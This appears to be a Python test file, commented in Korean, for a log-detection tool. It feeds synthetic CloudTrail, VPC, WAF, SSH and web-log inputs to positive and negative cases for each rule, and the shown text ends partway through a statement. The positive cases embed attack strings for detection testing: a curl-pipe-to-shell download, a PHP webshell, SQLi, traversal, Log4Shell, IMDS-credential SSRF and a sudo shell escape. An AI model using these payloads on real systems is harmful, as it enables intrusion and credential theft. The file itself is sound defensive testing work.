"""규칙 검증(ADS의 Validation 칸): 모든 탐지 규칙마다 '걸려야 하는 예'와 '걸리면 안 되는 비슷한 예'를 하나씩 둔다.

- 규칙이 새로 생기면 logsight/rulespec.py에 명세를, 여기에 양성·음성 예를 함께 넣어야 테스트가 통과한다.
- 입력은 모두 합성이고 IP는 문서용 대역(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)만 쓴다.
- 기준값(5건, 10분 등)은 rulespec.SPEC['when']과 같아야 한다. 음성 예는 기준 바로 아래로 만든다.
실행: python -m unittest discover -s tests -v
"""
from __future__ import annotations

import json
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from logsight.detect import RULES, run_detections  # noqa: E402
from logsight.normalize import (cloudtrail_record_to_event, parse_guardduty,  # noqa: E402
                                parse_sshauth, parse_vpcflow, parse_waf)
from logsight.rulespec import SPEC  # noqa: E402
from logsight.web import webdetect, weblog, webscan  # noqa: E402
from logsight.web.webprofile import SiteProfile  # noqa: E402

T0 = datetime(2026, 10, 11, 5, 0, tzinfo=timezone.utc)
ATK = "198.51.100.7"
ACCT = "111122223333"


# ------------------------------------------------------------------ 입력 만들기
def ct(i, name, src="iam", ip=ATK, ident=None, params=None, err=None, sec=60, **kw):
    r = {"eventTime": (T0 + timedelta(seconds=i * sec)).strftime("%Y-%m-%dT%H:%M:%SZ"),
         "eventSource": f"{src}.amazonaws.com", "eventName": name, "sourceIPAddress": ip,
         "userIdentity": ident or {"type": "IAMUser", "userName": "dev",
                                   "arn": f"arn:aws:iam::{ACCT}:user/dev", "accessKeyId": "AKIAEXAMPLEKEY01"},
         "requestParameters": params or {}}
    if err:
        r["errorCode"] = err
    r.update(kw)
    return cloudtrail_record_to_event(r, f"ct:{i}")


def role(inst="i-0abc"):
    return {"type": "AssumedRole", "arn": f"arn:aws:sts::{ACCT}:assumed-role/web/{inst}",
            "accessKeyId": "ASIAEXAMPLEKEY01"}


ROOT_ID = {"type": "Root", "accountId": ACCT, "arn": f"arn:aws:iam::{ACCT}:root"}


def vpc(i, src, sp, dp, act="ACCEPT", dst="10.0.0.5"):
    t = int(T0.timestamp()) + i * 5
    return f"2 {ACCT} eni-0example {src} {dst} {sp} {dp} 6 5 400 {t} {t + 5} {act} OK"


def waf(i, action, labels=(), counted=(), args="id=1"):
    r = {"timestamp": int((T0 + timedelta(seconds=i)).timestamp() * 1000), "action": action,
         "httpRequest": {"clientIp": ATK, "uri": "/item", "args": args, "httpMethod": "GET", "headers": []},
         "labels": [{"name": n} for n in labels],
         "nonTerminatingMatchingRules": [{"ruleId": c} for c in counted]}
    return json.dumps(r)


def alb(i, path, st):
    t = (T0 + timedelta(seconds=i)).strftime("%Y-%m-%dT%H:%M:%S.000000Z")
    return (f'http {t} app/demo/abc {ATK}:44322 10.0.1.10:80 0.000 0.001 0.000 {st} {st} 34 366 '
            f'"GET http://demo{path} HTTP/1.1" "Mozilla/5.0" - - '
            f'arn:aws:elasticloadbalancing:ap-northeast-2:{ACCT}:targetgroup/t/1 "Root=1-x" "-" "-" 0 '
            f'{t} "forward" "-" "-" "10.0.1.10:80" "{st}" "-" "-"')


def ssh(i, kind, ip=ATK, user="admin"):
    ts = (T0 + timedelta(seconds=i * 10)).strftime("%b %d %H:%M:%S")
    if kind == "fail":
        return f"{ts} web sshd[{100 + i}]: Failed password for {user} from {ip} port {40000 + i} ssh2"
    return f"{ts} web sshd[{100 + i}]: Accepted password for {user} from {ip} port {40000 + i} ssh2"


def gd(sev):
    return json.dumps({"Id": "f1", "Type": "UnauthorizedAccess:EC2/SSHBruteForce", "Severity": sev,
                       "Title": "t", "CreatedAt": "2026-10-11T05:00:00Z",
                       "Resource": {"ResourceType": "Instance", "InstanceDetails": {"InstanceId": "i-0abc"}},
                       "Service": {"Action": {}, "Count": 1}})


def acc(i, path, st=200, by=100, ua="Mozilla/5.0", method="GET", ref="-", ip=ATK, sec=10):
    ts = (T0 + timedelta(seconds=i * sec)).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {st} {by} "{ref}" "{ua}"'


def vpcb(i, nbytes, src="10.0.0.5", dst="203.0.113.60"):
    """사내 서버에서 외부로 nbytes를 보낸 흐름 한 줄(5분 간격)."""
    t = int(T0.timestamp()) + i * 300
    return f"2 {ACCT} eni-0example {src} {dst} 51000 443 6 1000 {nbytes} {t} {t + 60} ACCEPT OK"


def aws_rules(evs, env=None):
    return {f.rule for f in run_detections([e for e in evs if e], env or {})}


PRIVATE = SiteProfile(private_object_paths=["/order.php"])  # 남의 것을 열면 안 되는 경로(프로필에 적음)


def web_rules(lines, profile=None):
    evs = weblog.parse_access("\n".join(lines), "access.log")
    return {f.rule for f in webdetect.run_web_detections(evs, profile or SiteProfile())}


def _robots_traffic(hidden_after_robots: bool):
    """정상 사용자 3명이 공개 페이지를 보고, 공격자가 robots.txt를 읽은 뒤 숨은 경로를 연다(음성: 숨은 경로를
    robots.txt보다 먼저 연 사용자가 있어 '남들도 가는 경로'가 된다)."""
    lines = [acc(i, p, ip=f"192.0.2.{10 + i}") for i in range(3) for p in ("/", "/product.php?id=1")]
    if not hidden_after_robots:
        lines.append(acc(0, "/9cf787dfb273/", ip="192.0.2.10"))
    lines += [acc(5, "/robots.txt"), acc(6, "/9cf787dfb273/")]
    return lines


def file_rules(content, rel="shell.php"):
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
        findings, _ = webscan.scan_webroot(SiteProfile(webroot=d))
        return {f.rule for f in findings}


INST_ENV = {"instances": [{"instance_id": "i-0abc", "public_ip": "203.0.113.10", "private_ip": "10.0.0.5"}]}
TRUST_ENV = {"trusted_ips": ["192.0.2.0/24"]}


def host(i, msg, proc="sudo"):
    """auth.log의 sudo·su·useradd 줄(합성)."""
    ts = (T0 + timedelta(seconds=i * 10)).strftime("%b %d %H:%M:%S")
    return f"{ts} web {proc}[{300 + i}]: {msg}"


def host_rules(lines):
    return aws_rules(parse_sshauth("\n".join(lines), year=2026))


def sudo(who, cmd, denied=False):
    mid = "user NOT in sudoers ; " if denied else ""
    return f"{who} : {mid}TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND={cmd}"


def console(i, ok, ip=ATK):
    return ct(i, "ConsoleLogin", "signin", ip=ip, sec=30,
              responseElements={"ConsoleLogin": "Success" if ok else "Failure"},
              additionalEventData={"MFAUsed": "Yes"})


def burst(name, n, src="iam", err=None, sec=60, **kw):
    return [ct(i, name if isinstance(name, str) else name[i % len(name)], src=src, err=err, sec=sec, **kw)
            for i in range(n)]


# ------------------------------------------------------------------ 규칙별 (양성, 음성)
# 값은 () -> 걸린 규칙 집합. 양성에는 그 규칙이 있어야 하고, 음성에는 없어야 한다.
CASES = {
    "CT_LOGGING_TAMPER": (lambda: aws_rules([ct(0, "StopLogging", "cloudtrail")]),
                          lambda: aws_rules([ct(0, "StartLogging", "cloudtrail")])),
    "CT_ROOT_USAGE": (lambda: aws_rules([ct(0, "ListBuckets", "s3", ident=ROOT_ID)]),
                      lambda: aws_rules([ct(0, "ListBuckets", "s3", ident=ROOT_ID, eventType="AwsServiceEvent")])),
    "CT_IAM_PERSISTENCE": (lambda: aws_rules([ct(0, "CreateAccessKey")]),
                           lambda: aws_rules([ct(0, "ListAccessKeys")])),
    "CT_SG_OPENED": (lambda: aws_rules([ct(0, "AuthorizeSecurityGroupIngress", "ec2",
                                           params={"ipPermissions": {"items": [{"ipRanges": {"items": [
                                               {"cidrIp": "0.0.0.0/0"}]}}]}})]),
                     lambda: aws_rules([ct(0, "AuthorizeSecurityGroupIngress", "ec2",
                                           params={"ipPermissions": {"items": [{"ipRanges": {"items": [
                                               {"cidrIp": "192.0.2.0/24"}]}}]}})])),
    "CT_S3_PUBLIC": (lambda: aws_rules([ct(0, "PutBucketAcl", "s3", params={"x-amz-acl": ["public-read"]})]),
                     lambda: aws_rules([ct(0, "PutBucketAcl", "s3", params={"x-amz-acl": ["private"]})])),
    "CT_SNAPSHOT_SHARE": (lambda: aws_rules([ct(0, "ModifySnapshotAttribute", "ec2",
                                                params={"createVolumePermission": {"add": {"items": [
                                                    {"userId": "444455556666"}]}}})]),
                          lambda: aws_rules([ct(0, "ModifySnapshotAttribute", "ec2",
                                                params={"attributeType": "description"})])),
    "CT_SECRET_ACCESS": (lambda: aws_rules([ct(i, "GetSecretValue", "secretsmanager", params={"secretId": f"app/s{i}"})
                                            for i in range(5)]),
                         lambda: aws_rules([ct(i, "GetSecretValue", "secretsmanager", params={"secretId": f"app/s{i}"})
                                            for i in range(4)])),
    "CT_INSTANCE_EXEC": (lambda: aws_rules([ct(0, "SendSSHPublicKey", "ec2-instance-connect",
                                               params={"instanceId": "i-0abc", "instanceOSUser": "ec2-user"})]),
                         lambda: aws_rules([ct(0, "ModifyInstanceAttribute", "ec2",
                                               params={"instanceId": "i-0abc", "disableApiTermination": {"value": True}})])),
    "CT_SERVERLESS_CHANGE": (lambda: aws_rules([ct(0, "UpdateFunctionCode20150331v2", "lambda",
                                                   params={"functionName": "billing"})]),
                             lambda: aws_rules([ct(0, "AddPermission20150331v2", "lambda",
                                                   params={"functionName": "billing", "principal": f"arn:aws:iam::{ACCT}:root"},
                                                   recipientAccountId=ACCT)])),
    "CT_DATA_DESTRUCTION": (lambda: aws_rules([ct(0, "PutBucketVersioning", "s3",
                                                  params={"bucketName": "data", "VersioningConfiguration": {"Status": "Suspended"}})]),
                            lambda: aws_rules([ct(0, "PutBucketVersioning", "s3",
                                                  params={"bucketName": "data", "VersioningConfiguration": {"Status": "Enabled"}})])),
    "CT_ACCOUNT_SECURITY": (lambda: aws_rules([ct(0, "DeactivateMFADevice", params={"userName": "dev"})]),
                            lambda: aws_rules([ct(0, "EnableMFADevice", params={"userName": "dev"})])),
    "CT_CONSOLE_NO_MFA": (lambda: aws_rules([ct(0, "ConsoleLogin", "signin", additionalEventData={"MFAUsed": "No"})]),
                          lambda: aws_rules([ct(0, "ConsoleLogin", "signin",
                                                additionalEventData={"MFAUsed": "Yes"})])),
    "CT_UNTRUSTED_IP": (lambda: aws_rules([ct(0, "ListBuckets", "s3")], TRUST_ENV),
                        lambda: aws_rules([ct(0, "ListBuckets", "s3", ip="192.0.2.5")], TRUST_ENV)),
    "CT_INSTANCE_CRED_OUTSIDE": (lambda: aws_rules([ct(0, "ListBuckets", "s3", ident=role())], INST_ENV),
                                 lambda: aws_rules([ct(0, "ListBuckets", "s3", ident=role(), ip="203.0.113.10")],
                                                   INST_ENV)),
    "CT_INSTANCE_CRED_MULTI_IP": (
        lambda: aws_rules([ct(0, "ListBuckets", "s3", ident=role(), ip="203.0.113.10"),
                           ct(1, "ListBuckets", "s3", ident=role(), ip="203.0.113.10"),
                           ct(2, "ListBuckets", "s3", ident=role(), ip=ATK)]),
        lambda: aws_rules([ct(i, "ListBuckets", "s3", ident=role(), ip="203.0.113.10") for i in range(3)])),
    "CT_ACCESS_DENIED_BURST": (lambda: aws_rules(burst("ListUsers", 5, err="AccessDenied")),
                               lambda: aws_rules(burst("ListUsers", 4, err="AccessDenied"))),
    "CT_DISCOVERY_BURST": (lambda: aws_rules(burst(["ListUsers", "ListRoles", "ListPolicies", "GetUser"], 4)),
                           lambda: aws_rules(burst(["ListUsers", "ListRoles", "ListPolicies"], 4))),
    "CT_S3_BULK_READ": (lambda: aws_rules(burst("GetObject", 20, src="s3", sec=10)),
                        lambda: aws_rules(burst("GetObject", 19, src="s3", sec=10))),
    "CT_RUN_INSTANCES_BURST": (lambda: aws_rules(burst("RunInstances", 5, src="ec2")),
                               lambda: aws_rules(burst("RunInstances", 5, src="ec2",
                                                       err="Client.InstanceLimitExceeded"))),
    "CT_RESOURCE_PUBLIC": (lambda: aws_rules([ct(0, "ModifyDBInstance", "rds",
                                                 params={"dBInstanceIdentifier": "db1", "publiclyAccessible": True})]),
                           lambda: aws_rules([ct(0, "ModifyDBInstance", "rds",
                                                 params={"dBInstanceIdentifier": "db1", "publiclyAccessible": False})])),
    "CT_DEFENSE_IMPAIR": (lambda: aws_rules([ct(0, "DisassociateWebACL", "wafv2",
                                                params={"resourceArn": "arn:aws:elasticloadbalancing:x"})]),
                          lambda: aws_rules([ct(0, "AssociateWebACL", "wafv2",
                                                params={"resourceArn": "arn:aws:elasticloadbalancing:x"})])),
    "CT_DATA_EXPORT": (lambda: aws_rules([ct(0, "PutBucketReplication", "s3", recipientAccountId=ACCT, params={
                           "bucketName": "data", "ReplicationConfiguration": {"Rule": {"Destination": {
                               "Bucket": "arn:aws:s3:::x", "Account": "444455556666"}}}})]),
                       lambda: aws_rules([ct(0, "PutBucketReplication", "s3", recipientAccountId=ACCT, params={
                           "bucketName": "data", "ReplicationConfiguration": {"Rule": {"Destination": {
                               "Bucket": "arn:aws:s3:::x", "Account": ACCT}}}})])),
    "CT_KEY_EXPOSED": (lambda: aws_rules([ct(0, "PutUserPolicy", params={
                           "userName": "dev", "policyName": "AWSExposedCredentialPolicy_DO_NOT_REMOVE"})]),
                       lambda: aws_rules([ct(0, "PutUserPolicy", params={"userName": "dev", "policyName": "s3-read"})])),
    "VPC_PORT_SCAN": (lambda: aws_rules(parse_vpcflow("\n".join(vpc(i, ATK, 51000, 20 + i) for i in range(10)))),
                      lambda: aws_rules(parse_vpcflow("\n".join(vpc(i, ATK, 51000, 20 + i) for i in range(9))))),
    "VPC_REMOTE_ADMIN_EXPOSED": (lambda: aws_rules(parse_vpcflow(vpc(0, ATK, 51000, 22))),
                                 lambda: aws_rules(parse_vpcflow(vpc(0, ATK, 51000, 22, act="REJECT")))),
    "WAF_SQLI_NOT_BLOCKED": (lambda: aws_rules(parse_waf(waf(0, "ALLOW", counted=["SQLi_QUERYARGUMENTS"]))),
                             lambda: aws_rules(parse_waf(waf(0, "ALLOW", counted=["SizeRestrictions_BODY"])))),
    "WAF_BLOCKED": (lambda: aws_rules(parse_waf(waf(0, "BLOCK"))),
                    lambda: aws_rules(parse_waf(waf(0, "ALLOW")))),
    "SSH_BRUTE_FORCE": (lambda: aws_rules(parse_sshauth("\n".join(ssh(i, "fail") for i in range(5)), year=2026)),
                        lambda: aws_rules(parse_sshauth("\n".join(ssh(i, "fail") for i in range(4)), year=2026))),
    "SSH_SUCCESS_AFTER_FAIL": (
        lambda: aws_rules(parse_sshauth("\n".join([ssh(0, "fail"), ssh(1, "fail"), ssh(2, "ok")]), year=2026)),
        lambda: aws_rules(parse_sshauth("\n".join([ssh(0, "fail"), ssh(2, "ok")]), year=2026))),
    "HOST_PRIV_ESC": (lambda: host_rules([host(0, sudo("www-data", "/usr/bin/find . -exec /bin/sh -p ; -quit"))]),
                      lambda: host_rules([host(0, sudo("ubuntu", "/usr/bin/systemctl restart nginx"))])),
    "HOST_PRIV_ESC_FAIL": (lambda: host_rules([host(i, sudo("dev", "/bin/bash", denied=True)) for i in range(3)]),
                           lambda: host_rules([host(i, sudo("dev", "/bin/bash", denied=True)) for i in range(2)])),
    "HOST_ACCOUNT_CREATED": (lambda: host_rules([host(0, sudo("root", "/usr/sbin/useradd -m svc"))]),
                             lambda: host_rules([host(0, sudo("root", "/usr/sbin/userdel old"))])),
    "CT_CONSOLE_BRUTE": (lambda: aws_rules([console(i, False) for i in range(5)]),
                         lambda: aws_rules([console(i, False) for i in range(4)] + [console(5, True)])),
    "GD_FINDING": (lambda: aws_rules(parse_guardduty(gd(5))),
                   lambda: aws_rules(parse_guardduty("{}"))),
    # --- 웹서버 로그
    "WEBLOG_SQLI": (lambda: web_rules([acc(0, "/s.php?q=1%27%20union%20select%20pw%20from%20u")]),
                    lambda: web_rules([acc(0, "/s.php?q=select%20color%20from%20menu")])),
    "WEBLOG_TRAVERSAL": (lambda: web_rules([acc(0, "/v.php?f=../../etc/passwd")]),
                         lambda: web_rules([acc(0, "/v.php?f=report.pdf")])),
    "WEBLOG_RFI": (lambda: web_rules([acc(0, "/i.php?page=http://203.0.113.9/x.txt")]),
                   lambda: web_rules([acc(0, "/i.php?page=about")])),
    "WEBLOG_CMD_INJECTION": (lambda: web_rules([acc(0, "/ping.php?ip=1.1.1.1;id")]),
                             lambda: web_rules([acc(0, "/ping.php?ip=1.1.1.1")])),
    "WEBLOG_XSS": (lambda: web_rules([acc(0, "/s.php?q=%3Cscript%3Ealert(1)%3C/script%3E")]),
                   lambda: web_rules([acc(0, "/s.php?q=script")])),
    "WEBLOG_SCANNER": (lambda: web_rules([acc(0, "/", ua="sqlmap/1.7")]),
                       lambda: web_rules([acc(0, "/", ua="Mozilla/5.0")])),
    "WEBLOG_ENUM_404": (lambda: web_rules([acc(i, f"/n{i}", st=404) for i in range(15)]),
                        lambda: web_rules([acc(i, f"/n{i}", st=404) for i in range(14)])),
    "WEBLOG_SENSITIVE_FILE": (lambda: web_rules([acc(0, "/.env", st=404)]),
                              lambda: web_rules([acc(0, "/env.html", st=404)])),
    "WEBLOG_WEBSHELL_ACCESS": (lambda: web_rules([acc(0, "/img/a.php?cmd=whoami")]),
                               lambda: web_rules([acc(0, "/img/a.php?cmd=whoami", st=404)])),
    "WEBLOG_UPLOAD_EXEC": (lambda: web_rules([acc(0, "/uploads/x.php")]),
                           lambda: web_rules([acc(0, "/uploads/x.jpg")])),
    "WEBLOG_AUTH_BRUTE": (lambda: web_rules([acc(i, "/login", method="POST") for i in range(10)]),
                          lambda: web_rules([acc(i, "/login", method="POST") for i in range(9)])),
    "WEBLOG_AUTH_SUCCESS_AFTER_FAIL": (
        lambda: web_rules([acc(i, "/login", method="POST") for i in range(5)] + [acc(6, "/login", 302, method="POST")]),
        lambda: web_rules([acc(i, "/login", method="POST") for i in range(4)] + [acc(6, "/login", 302, method="POST")])),
    "WEBLOG_CODE_IN_HEADER": (lambda: web_rules([acc(0, "/", ua="<?php system($_GET['c']); ?>")]),
                              lambda: web_rules([acc(0, "/", ua="php-client/1.0")])),
    "WEBLOG_ADMIN_ACCESS": (lambda: web_rules([acc(0, "/admin/users")]),
                            lambda: web_rules([acc(0, "/admin/users")], SiteProfile(trusted_ips=[ATK + "/32"]))),
    "WEBLOG_SSRF": (lambda: web_rules([acc(0, "/fetch.php?url=http://169.254.169.254/latest/meta-data/")]),
                    lambda: web_rules([acc(0, "/fetch.php?url=https://www.example.com/")])),
    "WEBLOG_SSRF_IMDS": (
        lambda: web_rules([acc(0, "/fetch.php?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/")]),
        lambda: web_rules([acc(0, "/fetch.php?url=http://127.0.0.1/internal/stats.php")])),
    "WEBLOG_ROBOTS_HIDDEN": (
        lambda: web_rules(_robots_traffic(hidden_after_robots=True)),
        lambda: web_rules(_robots_traffic(hidden_after_robots=False))),
    "WEBLOG_OPEN_REDIRECT": (lambda: web_rules([acc(0, "/go?next=https://evil.example/")]),
                             lambda: web_rules([acc(0, "/go?next=/home")])),
    "WEBLOG_IDOR_ENUM": (lambda: web_rules([acc(i, f"/order.php?id={i}") for i in range(10)], PRIVATE),
                         lambda: web_rules([acc(i, f"/order.php?id={i}") for i in range(9)], PRIVATE)),
    "WEBLOG_ADMIN_FORGED": (lambda: web_rules([acc(0, "/admin/users")]),
                            lambda: web_rules([acc(0, "/admin/login.php", 302, method="POST"),
                                               acc(1, "/admin/users")])),
    "WEBLOG_CSRF_SUSPECT": (lambda: web_rules([acc(0, "/admin/delete", method="POST", ref="https://evil.example/")]),
                            lambda: web_rules([acc(0, "/admin/delete", method="POST", ref="http://localhost/admin")])),
    "WEBLOG_BACKUP_LEAK": (lambda: web_rules([acc(0, "/backup.zip")]),
                           lambda: web_rules([acc(0, "/backup.zip", st=404)])),
    "WEBLOG_DIR_LISTING": (lambda: web_rules([acc(0, "/uploads/")]),
                           lambda: web_rules([acc(0, "/uploads/", st=403)])),
    "WEBLOG_EXPLOIT_PROBE": (lambda: web_rules([acc(0, "/", ua="${jndi:ldap://203.0.113.9/a}")]),
                             lambda: web_rules([acc(0, "/", ua="curl/8.0")])),
    "WEBLOG_EXPLOIT_5XX": (lambda: web_rules([acc(0, "/v.php?f=../../etc/passwd", st=500)]),
                           lambda: web_rules([acc(0, "/v.php?f=report.pdf", st=500)])),
    "WEBLOG_LARGE_EXFIL": (lambda: web_rules([acc(0, "/v.php?f=../../etc/passwd", by=60000)]),
                           lambda: web_rules([acc(0, "/v.php?f=../../etc/passwd", by=40000)])),
    # --- 2026-11-29 탐지 범위 보강
    "CT_RESOURCE_HIJACK": (lambda: aws_rules([ct(0, "PutUseCaseForModelAccess", "bedrock")]),
                           lambda: aws_rules([ct(0, "ListFoundationModels", "bedrock")])),
    "CT_CROSS_ACCOUNT": (lambda: aws_rules([ct(0, "AssumeRole", "sts", recipientAccountId=ACCT, params={"roleArn": "r"},
                                               ident={"type": "AWSAccount", "accountId": "444455556666"})]),
                         lambda: aws_rules([ct(0, "AssumeRole", "sts", recipientAccountId=ACCT, params={"roleArn": "r"},
                                               ident={"type": "AWSAccount", "accountId": "444455556666"})],
                                           {"trusted_accounts": ["444455556666"]})),
    "CT_UNUSED_REGION": (lambda: aws_rules([ct(0, "RunInstances", "ec2", awsRegion="sa-east-1")],
                                           {"regions": ["ap-northeast-2"]}),
                         lambda: aws_rules([ct(0, "DescribeInstances", "ec2", awsRegion="sa-east-1")],
                                           {"regions": ["ap-northeast-2"]})),
    "CT_ACCOUNT_LOCKOUT": (lambda: aws_rules(burst(["DeleteLoginProfile", "DeleteUser"], 5)),
                           lambda: aws_rules(burst(["DeleteLoginProfile", "DeleteUser"], 4))),
    "CT_KEY_MULTI_IP": (lambda: aws_rules([ct(0, "ListBuckets", "s3", ip="203.0.113.10"), ct(1, "ListBuckets", "s3")]),
                        lambda: aws_rules([ct(0, "ListBuckets", "s3", ip="203.0.113.10"),
                                           ct(11, "ListBuckets", "s3")])),
    "VPC_LATERAL_SCAN": (lambda: aws_rules(parse_vpcflow("\n".join(
                             vpc(i, "10.0.0.9", 51000, 22, act="REJECT", dst=f"10.0.1.{i}") for i in range(15)))),
                         lambda: aws_rules(parse_vpcflow("\n".join(
                             vpc(i, "10.0.0.9", 51000, 22, act="ACCEPT", dst=f"10.0.1.{i}") for i in range(15))))),
    "VPC_MINING_POOL": (lambda: aws_rules(parse_vpcflow(vpc(0, "10.0.0.5", 51000, 3333, dst="203.0.113.50"))),
                        lambda: aws_rules(parse_vpcflow(vpc(0, "10.0.0.5", 51000, 443, dst="203.0.113.50")))),
    "VPC_LARGE_OUTBOUND": (lambda: aws_rules(parse_vpcflow("\n".join(
                               vpcb(i, 300 << 20) for i in range(4)))),
                           lambda: aws_rules(parse_vpcflow("\n".join(vpcb(i, 200 << 20) for i in range(4))))),
    "HOST_PERSISTENCE": (lambda: host_rules([host(0, sudo("dev", "/usr/bin/crontab -e"))]),
                         lambda: host_rules([host(0, sudo("dev", "/usr/bin/crontab -l"))])),
    "HOST_LOG_TAMPER": (lambda: host_rules([host(0, sudo("dev", "/usr/bin/rm -f /var/log/auth.log"))]),
                        lambda: host_rules([host(0, sudo("dev", "/usr/bin/tail -n 50 /var/log/auth.log"))])),
    "HOST_FIREWALL_OFF": (lambda: host_rules([host(0, sudo("dev", "/usr/sbin/iptables -F"))]),
                          lambda: host_rules([host(0, sudo("dev", "/usr/sbin/iptables -L"))])),
    "HOST_TOOL_DOWNLOAD": (lambda: host_rules([host(0, sudo("dev", "/usr/bin/curl -s http://203.0.113.9/x.sh | sh"))]),
                           lambda: host_rules([host(0, sudo("dev", "/usr/bin/curl -s https://example.com/status"))])),
    "WEBLOG_INJECTION_OTHER": (lambda: web_rules([acc(0, "/login?user[$ne]=x&pass[$ne]=x")]),
                               lambda: web_rules([acc(0, "/login?user=alice&pass=x")])),
    "WEBLOG_FLOOD": (lambda: web_rules([acc(i, f"/?n={i}", sec=0.05) for i in range(600)]),
                     lambda: web_rules([acc(i, f"/?n={i}", sec=0.2) for i in range(600)])),
    # --- 파일 검사
    "FILE_WEBSHELL": (lambda: file_rules("<?php eval(base64_decode($_POST['x'])); system($_GET['c']); ?>"),
                      lambda: file_rules("<?php echo 'hello'; ?>")),
    "FILE_SUSPICIOUS": (lambda: file_rules("<?php preg_replace('/x/e', 'y', 'z'); ?>"),
                        lambda: file_rules("<?php echo 'hello'; ?>")),
}


class RuleSpecCompleteness(unittest.TestCase):
    def test_every_rule_has_spec_and_validation(self):
        self.assertEqual(set(RULES), set(SPEC), "규칙과 명세(rulespec.SPEC)가 맞지 않음")
        self.assertEqual(set(RULES), set(CASES), "검증 예(CASES)가 없는 규칙이 있음")
        for r, s in SPEC.items():
            for k in ("logs", "when", "blind", "fp", "first"):
                self.assertTrue(s.get(k), f"{r}의 {k}가 비어 있음")

    def test_doc_is_up_to_date(self):
        sys.path.insert(0, str(ROOT / "scripts"))
        from rule_spec_doc import render
        doc = (ROOT / "docs" / "규칙_명세.md").read_text(encoding="utf-8")
        self.assertEqual(doc, render(), "docs/규칙_명세.md가 오래됨: python scripts/rule_spec_doc.py 실행")


class RuleExtensions(unittest.TestCase):
    """기존 규칙의 범위를 넓힌 조건(규칙마다 양성 1개는 CASES에 있고, 여기서는 넓힌 조건만 본다)."""
    OTHER = "444455556666"

    def test_logging_tamper_more_services(self):
        for name, src in (("DeleteResolverQueryLogConfig", "route53resolver"), ("LeaveOrganization", "organizations"),
                          ("DeleteLogGroup", "logs"), ("DisableSecurityHub", "securityhub")):
            self.assertIn("CT_LOGGING_TAMPER", aws_rules([ct(0, name, src)]), name)
        self.assertIn("CT_LOGGING_TAMPER", aws_rules([ct(0, "PutBucketLifecycle", "s3",
                                                         params={"bucketName": "org-cloudtrail-logs"})]))
        self.assertNotIn("CT_LOGGING_TAMPER", aws_rules([ct(0, "PutBucketLifecycle", "s3",
                                                            params={"bucketName": "user-uploads"})]))

    def test_nacl_open(self):
        p = {"networkAclId": "acl-1", "ruleNumber": 100, "egress": False, "ruleAction": "allow", "cidrBlock": "0.0.0.0/0"}
        self.assertIn("CT_SG_OPENED", aws_rules([ct(0, "CreateNetworkAclEntry", "ec2", params=p)]))
        self.assertNotIn("CT_SG_OPENED", aws_rules([ct(0, "CreateNetworkAclEntry", "ec2", params=p | {"egress": True})]))
        self.assertNotIn("CT_SG_OPENED", aws_rules([ct(0, "CreateNetworkAclEntry", "ec2", params=p | {"ruleAction": "deny"})]))

    def test_cross_account_shares(self):
        pol = json.dumps({"Statement": [{"Effect": "Allow", "Principal": {"AWS": f"arn:aws:iam::{self.OTHER}:root"},
                                         "Action": "s3:GetObject", "Resource": "*"}]})
        own = json.dumps({"Statement": [{"Effect": "Allow", "Principal": {"AWS": f"arn:aws:iam::{ACCT}:role/app"},
                                         "Action": "s3:GetObject", "Resource": "*"}]})
        self.assertIn("CT_S3_PUBLIC", aws_rules([ct(0, "PutBucketPolicy", "s3", params={"bucketName": "b", "bucketPolicy": pol},
                                                    recipientAccountId=ACCT)]))
        self.assertNotIn("CT_S3_PUBLIC", aws_rules([ct(0, "PutBucketPolicy", "s3", params={"bucketName": "b", "bucketPolicy": own},
                                                       recipientAccountId=ACCT)]))
        rds = {"dBSnapshotIdentifier": "db1", "attributeName": "restore", "valuesToAdd": [self.OTHER]}
        self.assertIn("CT_SNAPSHOT_SHARE", aws_rules([ct(0, "ModifyDBSnapshotAttribute", "rds", params=rds,
                                                         recipientAccountId=ACCT)]))

    def test_instance_exec_userdata_and_ssm(self):
        self.assertIn("CT_INSTANCE_EXEC", aws_rules([ct(0, "ModifyInstanceAttribute", "ec2",
                                                        params={"instanceId": "i-0abc", "userData": "<sensitiveDataRemoved>"})]))
        self.assertIn("CT_INSTANCE_EXEC", aws_rules([ct(0, "SendCommand", "ssm", params={"documentName": "AWS-RunShellScript"},
                                                        err="AccessDenied")]))

    def test_secret_access_single_calls(self):
        self.assertIn("CT_SECRET_ACCESS", aws_rules([ct(0, "GetPasswordData", "ec2", params={"instanceId": "i-0abc"})]))
        ud = [ct(i, "DescribeInstanceAttribute", "ec2", params={"instanceId": f"i-{i}", "attribute": "userData"})
              for i in range(5)]
        self.assertIn("CT_SECRET_ACCESS", aws_rules(ud))
        other = [ct(i, "DescribeInstanceAttribute", "ec2", params={"instanceId": f"i-{i}", "attribute": "instanceType"})
                 for i in range(5)]
        self.assertNotIn("CT_SECRET_ACCESS", aws_rules(other))
        ssm = [ct(i, "GetParameter", "ssm", params={"name": f"/app/p{i}", "withDecryption": True}) for i in range(5)]
        self.assertIn("CT_SECRET_ACCESS", aws_rules(ssm))
        plain = [ct(i, "GetParameter", "ssm", params={"name": f"/app/p{i}", "withDecryption": False}) for i in range(5)]
        self.assertNotIn("CT_SECRET_ACCESS", aws_rules(plain))

    def test_destruction_bursts(self):
        dels = [ct(i, "DeleteObject", "s3", params={"bucketName": "data", "key": f"k{i}"}, sec=10) for i in range(20)]
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules(dels))
        self.assertNotIn("CT_DATA_DESTRUCTION", aws_rules(dels[:19]))
        sse = [ct(i, "CopyObject", "s3", params={"bucketName": "data", "key": f"k{i}",
                                                 "x-amz-server-side-encryption-customer-algorithm": "AES256"}, sec=10)
               for i in range(5)]
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules(sse))
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "ScheduleKeyDeletion", "kms", params={"keyId": "k"})]))
        self.assertNotIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "DeleteDBInstance", "rds",
                                                              params={"dBInstanceIdentifier": "db", "skipFinalSnapshot": False})]))
        self.assertIn("CT_DATA_DESTRUCTION", aws_rules([ct(0, "DeleteDBInstance", "rds",
